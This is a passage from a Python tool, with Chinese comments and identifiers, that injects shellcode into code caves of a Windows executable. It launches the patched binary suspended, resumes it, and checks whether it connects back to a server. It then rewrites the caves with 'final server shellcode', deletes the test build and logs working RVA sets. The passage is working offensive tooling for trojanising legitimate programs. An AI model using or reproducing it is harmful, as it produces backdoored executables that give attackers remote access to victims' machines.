            False,  # bInheritHandles
            win32con.CREATE_SUSPENDED,  # dwCreationFlags: 以挂起状态创建
            None,  # newEnvironment
            None,  # currentDirectory
            startup_info,  # startupinfo
        )
        print(f"进程 '{pe_path}' 已成功启动，但处于暂停状态。")
        print(f"进程ID (PID): {dwProcessId}")
        return hProcess, hThread, dwProcessId, dwThreadId
    except Exception as e:
        print(f"启动进程失败: {e}")
        return None, None, None, None


def 恢复进程(hThread):
    """
    恢复一个被暂停的线程，从而让整个进程开始运行。
    """
    if hThread:
        win32process.ResumeThread(hThread)
        print("进程已恢复运行。")
        win32api.CloseHandle(hThread)  # 关闭线程句柄


import time


def main():
    missing_final = []
    for sc_config in Config.FINAL_SHELLCODES:
        for key in ("bin_file", "json_file"):
            path = sc_config[key]
            if not os.path.isfile(path):
                missing_final.append(path)
    if missing_final:
        print("[!] 最终服务器 shellcode 文件缺失:")
        for path in missing_final:
            print(f"    - {path}")
        return 1

    while True:
        检测并结束进程()
        if not 处理pe():
            print("[!] 未能为当前宿主找到可用 cave 或写入测试产物，停止。")
            return 1

        hProcess, hThread, pid, tid = 启动并暂停进程()
        if not hThread:
            print("[!] 启动测试进程失败。")
            return 1

        恢复进程(hThread)
        timeout_seconds = 1
        start_time = time.time()
        success = False
        print(f"[*] Waiting for process to connect (timeout: {timeout_seconds}s)...")
        # 新进程刚恢复时可能尚未出现在进程列表，先短暂等待再轮询；
        # 优先检查服务端连接状态，避免进程存在性检查的竞态导致提前 break。
        time.sleep(0.05)
        while time.time() - start_time < timeout_seconds:
            if 检测是否成功():
                print("\n[SUCCESS] Process connected successfully!")
                success = True
                break
            if not 进程是否存在():
                break
            time.sleep(0.01)

        检测并结束进程()
        if not success:
            print(
                f"\n[!] Timeout: Process did not connect within {timeout_seconds} seconds."
            )
            continue

        # 本地测试成功后，用最终服务器 shellcode 在同一组 cave 上重写最终产物。
        try:
            final_path = 生成最终服务器产物(Config.Current_found_rvas)
        except Exception as e:
            print(f"[!] 生成最终服务器产物失败: {e}")
            return 1

        # 只保留最终产物，删除中间测试产物。
        try:
            if os.path.exists(Config.OUTPUT_PE):
                os.remove(Config.OUTPUT_PE)
                print(f"[*] Removed intermediate test output: {Config.OUTPUT_PE}")
            else:
                print(f"[*] Intermediate test output already absent: {Config.OUTPUT_PE}")
        except OSError as e:
            print(f"[!] 删除中间测试产物失败: {e}")
            return 1

        canuse_json_file = Config.TARGET_PE + "_canuse.json"
        try:
            with open(canuse_json_file, "r", encoding="utf-8") as f:
                all_successful_rvas = json.load(f)
            if not isinstance(all_successful_rvas, list):
                all_successful_rvas = []
        except (FileNotFoundError, json.JSONDecodeError):
            all_successful_rvas = []

        if Config.Current_found_rvas not in all_successful_rvas:
            all_successful_rvas.append(Config.Current_found_rvas)
            with open(canuse_json_file, "w", encoding="utf-8") as f:
                json.dump(all_successful_rvas, f, indent=4)

        print(
            f"\n[SUCCESS] Successfully appended new RVA set to '{canuse_json_file}'."
        )
        print(f"[FINAL_OUTPUT] {final_path}", flush=True)
        return 0


if __name__ == "__main__":
    sys.exit(main())
